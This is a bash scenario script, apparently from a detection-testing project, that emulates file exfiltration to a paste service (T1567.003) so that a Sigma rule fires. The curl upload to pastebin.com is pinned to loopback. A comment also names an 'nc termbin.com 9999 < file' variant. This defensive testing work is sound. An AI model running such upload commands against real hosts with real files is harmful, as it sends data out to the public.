#!/usr/bin/env bash
# Paste service upload scenario (T1567.003): `curl --data-binary @file` aimed at a paste site.
#
# An intruder posts a stolen file as text to a paste service, from where anyone with the
# link can read it. The Sigma rule rules/sigma/linux/curl_upload_to_paste_service.yml fires
# on the exec of curl with an upload option and a command line that names one of those
# services.
#
# Safety: nothing leaves the machine. `--resolve` maps the service name to 127.0.0.1 before
# curl looks it up, so no DNS query is sent, and the connection goes to a loopback port on
# which nothing listens: curl fails to connect and exits non-zero, which the script
# ignores. The file is a throwaway line of text in a work directory of the scenario.
#
# The rule keys on the command line, not on a transfer, so the failed connection does not
# matter.
#
# Exactly one alert from the Sigma rule: one exec of curl.
#
# Not covered here: `nc termbin.com 9999 < file`, which carries the file by redirection, a
# paste service the rule does not list, and an upload by another program than curl.
#
# Usage:
#   1) terminal A: sudo target/release/agent run
#   2) terminal B: ./scenarios/linux/curl-upload-paste-service.sh
#   3) expected in terminal A:
#      T1567.003 - Linux curl uploads a file to a paste service

set -euo pipefail

. "$(dirname "${BASH_SOURCE[0]}")/../../lib/common.sh"

require_command curl

make_workdir WORK /tmp synthaea-scenario-paste-
echo "synthaea scenario paste marker" > "$WORK/notes.txt"

say "Posting $WORK/notes.txt to a paste service name that resolves to loopback (T1567.003)..."
curl --silent --connect-timeout 2 --data-binary "@$WORK/notes.txt" \
    --resolve pastebin.com:1:127.0.0.1 http://pastebin.com:1/api/api_post.php || true

done_msg "the T1567.003 alert"
